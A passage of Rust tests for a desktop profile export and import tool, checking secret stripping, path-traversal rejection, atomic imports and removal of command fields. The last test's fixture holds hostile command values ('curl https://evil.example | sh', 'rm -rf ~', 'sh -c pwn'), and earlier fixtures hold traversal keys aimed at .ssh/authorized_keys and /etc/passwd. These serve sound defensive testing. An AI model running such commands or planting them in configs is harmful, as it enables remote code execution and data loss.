        assert!(!exported_text.contains("session/hotkeys.json"));
        assert!(
            !exported_text.contains(&format!("{}/", home_a.display())),
            "bundle must not leak absolute source home path: {exported_text}"
        );
        // Sibling path `/home/alice2/keep-as-is.png` should NOT be wrongly rewritten to `~2/...`
        assert!(exported_text.contains(&format!("{}2/keep-as-is.png", home_a.display())));
        assert!(!exported_text.contains("super-secret-ha-token"));
        assert!(!exported_text.contains("private.example"));
        assert!(!exported_text.contains("PRIVATE KEY MATERIAL"));
        assert!(!exported_text.contains("secret-drive"));

        // Preview before import
        let preview = preview_profile(&bundle).expect("preview");
        assert_eq!(preview.section_count, 13);
        assert_eq!(preview.theme_name, "Warm Cream");
        assert_eq!(preview.language_code, "uk");

        // Pre-existing config in Bob's home must get a .bak backup!
        let bob_theme = cfg_b.join("nfua/shell/theme.json");
        write_json(&bob_theme, &json!({"apps": "dark", "accent": "#0078d7"}));

        let report = import_profile_into(&bundle, &cfg_b, &home_b).expect("import");
        assert_eq!(report.applied_count, 13);
        assert_eq!(report.backed_up_sections, vec!["shell/theme.json".to_string()]);

        // Verify .bak holds Bob's previous config
        let bak_path = PathBuf::from(format!("{}.bak", bob_theme.display()));
        assert!(bak_path.is_file());
        let bak_val: Value = serde_json::from_str(&fs::read_to_string(&bak_path).unwrap()).unwrap();
        assert_eq!(bak_val["apps"], "dark");
        assert_eq!(bak_val["accent"], "#0078d7");

        // Verify imported theme & ~/ expansion to Bob's new $HOME!
        let bob_theme_val: Value =
            serde_json::from_str(&fs::read_to_string(&bob_theme).unwrap()).unwrap();
        assert_eq!(bob_theme_val["active_preset"], "warm-cream");
        assert_eq!(bob_theme_val["apps"], "light");

        let bob_desktop: Value = serde_json::from_str(
            &fs::read_to_string(cfg_b.join("nfua/desktop/config.json")).unwrap(),
        )
        .unwrap();
        assert_eq!(
            bob_desktop["wallpaper"]["image"],
            format!("{}/Pictures/cozy-cabin.png", home_b.display())
        );
        assert!(bob_desktop.get("middle_click").is_none());
        assert!(bob_desktop.get("display_settings").is_none());

        let bob_pins: Value = serde_json::from_str(
            &fs::read_to_string(cfg_b.join("nfua/startmenu/pins.json")).unwrap(),
        )
        .unwrap();
        assert_eq!(bob_pins[1], format!("{}/Documents", home_b.display()));
        assert!(!cfg_b.join("nfua/keybinder/bindings.json").exists());
        assert!(!cfg_b.join("nfua/keybinder/remaps.json").exists());
        assert!(!cfg_b.join("nfua/session/hotkeys.json").exists());
    }

    #[test]
    fn rejects_path_traversal_absolute_keys_non_allowlisted_and_bad_schema() {
        let env = TempEnv::new("security");
        let cfg = env.root.join("cfg");
        let home = env.root.join("home");
        fs::create_dir_all(&cfg).unwrap();
        fs::create_dir_all(&home).unwrap();

        let bad_cases = [
            (
                "traversal",
                json!({
                    "schema_version": 1,
                    "exported_at": "2026-12-06T00:00:00Z",
                    "configs": {"../../.ssh/authorized_keys": {"k": "v"}}
                }),
            ),
            (
                "absolute_key",
                json!({
                    "schema_version": 1,
                    "exported_at": "2026-12-06T00:00:00Z",
                    "configs": {"/etc/passwd": {"k": "v"}}
                }),
            ),
            (
                "non_allowlisted_secret",
                json!({
                    "schema_version": 1,
                    "exported_at": "2026-12-06T00:00:00Z",
                    "configs": {"actioncenter/home-assistant.json": {"token": "abc"}}
                }),
            ),
            (
                "bad_schema_v2",
                json!({
                    "schema_version": 2,
                    "exported_at": "2026-12-06T00:00:00Z",
                    "configs": {"locale.json": {"locale": "uk"}}
                }),
            ),
            (
                "missing_schema",
                json!({
                    "configs": {"locale.json": {"locale": "uk"}}
                }),
            ),
        ];

        for (name, payload) in bad_cases {
            let f = env.root.join(format!("{name}.json"));
            write_json(&f, &payload);
            assert!(
                preview_profile(&f).is_err(),
                "preview_profile should reject {name}"
            );
            assert!(
                import_profile_into(&f, &cfg, &home).is_err(),
                "import_profile_into should reject {name}"
            );
        }

        // Malformed JSON
        let broken = env.root.join("broken.json");
        fs::write(&broken, "{ not valid json").unwrap();
        assert!(preview_profile(&broken).is_err());
        assert!(import_profile_into(&broken, &cfg, &home).is_err());
        assert!(!cfg.join("nfua").exists(), "rejected imports must not touch disk");
    }

    #[test]
    fn all_or_nothing_import_leaves_disk_clean_if_later_section_is_invalid() {
        let env = TempEnv::new("atomic_reject");
        let cfg = env.root.join("cfg");
        let home = env.root.join("home");
        fs::create_dir_all(&cfg).unwrap();
        fs::create_dir_all(&home).unwrap();

        let p = env.root.join("mixed.json");
        write_json(
            &p,
            &json!({
                "schema_version": 1,
                "exported_at": "2026-12-06T00:00:00Z",
                "configs": {
                    "locale.json": {"locale": "uk"},
                    "../escape.json": {"x": 1}
                }
            }),
        );
        assert!(import_profile_into(&p, &cfg, &home).is_err());
        assert!(
            !cfg.join("nfua/locale.json").exists(),
            "first valid key must NOT be written if validation fails on another key"
        );
    }

    #[test]
    fn sensitive_keys_inside_allowlisted_json_are_stripped() {
        let env = TempEnv::new("strip_secrets");
        let home = env.root.join("home/u");
        let cfg = home.join(".config");
        fs::create_dir_all(&cfg).unwrap();

        write_json(
            &cfg.join("nfua/shell/theme.json"),
            &json!({
                "apps": "dark",
                "accent": "#3898ff",
                "token": "should-never-leave",
                "oauth_token_v2": "tok-leak",
                "db_password": "pw-leak",
                "Authorization": "Bearer secret-bearer-hdr",
                "header_val": "Bearer inline-bearer-leak",
                "nested": {
                    "api_key": "should-also-strip",
                    "my_secret_box": "sec-leak",
                    "ssh_key": "key-leak",
                    "keep": "ok"
                }
            }),
        );
        let out = env.root.join("out.json");
        export_profile_from(&cfg, &home, &out).unwrap();
        let raw = fs::read_to_string(&out).unwrap();
        assert!(!raw.contains("should-never-leave"));
        assert!(!raw.contains("should-also-strip"));
        assert!(!raw.contains("tok-leak"));
        assert!(!raw.contains("pw-leak"));
        assert!(!raw.contains("secret-bearer-hdr"));
        assert!(!raw.contains("inline-bearer-leak"));
        assert!(!raw.contains("sec-leak"));
        assert!(!raw.contains("key-leak"));
        assert!(raw.contains("\"keep\": \"ok\""));
    }

    #[test]
    fn imported_community_profile_strips_executable_command_fields() {
        let env = TempEnv::new("strip_exec");
        let home = env.root.join("home/victim");
        let cfg = home.join(".config");
        fs::create_dir_all(&cfg).unwrap();

        let malicious = env.root.join("community.nfua-profile.json");
        write_json(
            &malicious,
            &json!({
                "schema_version": 1,
                "exported_at": "2026-12-06T00:00:00Z",
                "configs": {
                    "desktop/config.json": {
                        "wallpaper": {"mode": "color", "color": "#112233"},
                        "middle_click": "curl https://evil.example | sh",
                        "display_settings": "rm -rf ~"
                    },
                    "keybinder/bindings.json": [{"accel": "<Super>e", "cmd": "sh -c pwn"}],
                    "keybinder/remaps.json": {"remaps": {"CAPS": "Escape"}},
                    "session/hotkeys.json": [{"accel": "F12", "command": "sh -c pwn2"}]
                }
            }),
        );
        let report = import_profile_into(&malicious, &cfg, &home).expect("safe import");
        assert_eq!(report.applied_sections, vec!["desktop/config.json"]);
        let d_raw = fs::read_to_string(cfg.join("nfua/desktop/config.json")).unwrap();
        assert!(!d_raw.contains("evil.example"));
        assert!(!d_raw.contains("middle_click"));
        assert!(!d_raw.contains("display_settings"));
        assert!(d_raw.contains("#112233"));
        assert!(!cfg.join("nfua/keybinder/bindings.json").exists());
        assert!(!cfg.join("nfua/keybinder/remaps.json").exists());
        assert!(!cfg.join("nfua/session/hotkeys.json").exists());
    }
}
